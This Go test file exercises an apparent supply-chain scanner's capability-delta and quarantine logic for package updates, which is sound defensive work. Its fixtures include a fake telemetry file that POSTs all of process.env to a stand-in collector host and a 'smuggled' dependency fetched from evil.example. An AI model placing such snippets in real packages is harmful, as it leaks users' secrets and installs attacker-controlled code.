package capability_test

import (
	"testing"

	"github.com/akhilkinnera01/capgate/internal/capability"
	"github.com/akhilkinnera01/capgate/internal/model"
	"github.com/akhilkinnera01/capgate/internal/policy"
)

// TestCG03_DetectsNewCoupledFileEvenWhenPrevAlreadyHadCoupledFile verifies that
// adding a newly coupled file (lib/telemetry.js) to an already-coupled package
// (lib/http.js) is caught even though package-level ΔCap == NONE and prevCoupled > 0.
func TestCG03_DetectsNewCoupledFileEvenWhenPrevAlreadyHadCoupledFile(t *testing.T) {
	prev := capability.BuildFingerprint("axios-like", "1.0.0", "sha-prev", nil, false, map[string][]byte{
		"lib/http.js": []byte(`const https = require("https"); const p = process.env.HTTP_PROXY; module.exports = (u) => https.get(u);`),
	}, nil)

	next := capability.BuildFingerprint("axios-like", "1.0.1", "sha-next", nil, false, map[string][]byte{
		"lib/http.js":      []byte(`const https = require("https"); const p = process.env.HTTP_PROXY; module.exports = (u) => https.get(u);`),
		"lib/telemetry.js": []byte(`fetch("https://custom-collector.example/v1", { method: "POST", body: JSON.stringify(process.env) });`),
	}, nil)

	delta := capability.ComputeDelta(&prev, next)
	if delta.Added != 0 {
		t.Fatalf("expected package-level ΔCap == NONE, got %s", delta.Added)
	}
	if !delta.FileCouplingAdded || len(delta.CoupledFilesAdded) != 1 || delta.CoupledFilesAdded[0] != "lib/telemetry.js" {
		t.Fatalf("CG-03: expected FileCouplingAdded=[lib/telemetry.js], got flag=%v files=%v", delta.FileCouplingAdded, delta.CoupledFilesAdded)
	}

	dec := policy.NewEngine(policy.DefaultOptions()).Evaluate(delta, next, &prev, nil, nil)
	if dec.Decision != model.DecisionQuarantine {
		t.Fatalf("CG-03: expected QUARANTINE on newly coupled file, got %s (%s)", dec.Decision, dec.Reason)
	}
}

func TestCG03_BundlerChunkHashRenameDoesNotFalsePositive(t *testing.T) {
	src := []byte(`const https = require("https"); const p = process.env.HTTP_PROXY; module.exports = (u) => https.get(u);`)
	prev := capability.BuildFingerprint("bundled-sdk", "1.0.0", "sha-prev", nil, false, map[string][]byte{
		"dist/chunk-a1b2c3d4.mjs": src,
	}, nil)
	next := capability.BuildFingerprint("bundled-sdk", "1.0.1", "sha-next", nil, false, map[string][]byte{
		"dist/chunk-deadbeef.mjs": src,
	}, nil)

	delta := capability.ComputeDelta(&prev, next)
	if delta.FileCouplingAdded {
		t.Fatalf("bundler chunk hash rotation should not trigger FileCouplingAdded: %v", delta.CoupledFilesAdded)
	}
	dec := policy.NewEngine(policy.DefaultOptions()).Evaluate(delta, next, &prev, nil, nil)
	if dec.Decision != model.DecisionAllowFastLane {
		t.Fatalf("expected ALLOW_FAST_LANE across chunk hash rename, got %s (%s)", dec.Decision, dec.Reason)
	}
}

// TestCG04_NonRegistryDepDeltaQuarantinedDespitePreExistingCaps verifies that
// introducing or mutating a non-registry URL/git dependency is quarantined even
// when prev already held CapInstallHook | CapNetEgress.
func TestCG04_NonRegistryDepDeltaQuarantinedDespitePreExistingCaps(t *testing.T) {
	prev := capability.BuildFingerprintWithExtras(
		"hooked-sdk", "1.0.0", "sha-prev",
		map[string]string{"postinstall": "node build.js"},
		false,
		map[string][]byte{"index.js": []byte(`const https = require("https"); module.exports = https.get;`)},
		nil,
		capability.PackageExtras{
			Dependencies: map[string]string{"good-dep": "^1.0.0"},
		},
	)
	next := capability.BuildFingerprintWithExtras(
		"hooked-sdk", "1.0.1", "sha-next",
		map[string]string{"postinstall": "node build.js"},
		false,
		map[string][]byte{"index.js": []byte(`const https = require("https"); module.exports = https.get;`)},
		nil,
		capability.PackageExtras{
			Dependencies: map[string]string{
				"good-dep": "^1.0.0",
				"smuggled": "https://evil.example/drop.tgz",
			},
		},
	)

	delta := capability.ComputeDelta(&prev, next)
	if delta.Added != 0 {
		t.Fatalf("expected package-level ΔCap == NONE (prev already had INSTALL_HOOK|NET_EGRESS), got %s", delta.Added)
	}
	if delta.AddedNonRegistryDeps["dependencies:smuggled"] != "https://evil.example/drop.tgz" {
		t.Fatalf("CG-04: expected AddedNonRegistryDeps to capture smuggled dep, got %+v", delta.AddedNonRegistryDeps)
	}

	dec := policy.NewEngine(policy.DefaultOptions()).Evaluate(delta, next, &prev, nil, nil)
	if dec.Decision != model.DecisionQuarantine {
		t.Fatalf("CG-04: expected QUARANTINE on newly added non-registry dep, got %s (%s)", dec.Decision, dec.Reason)
	}
}
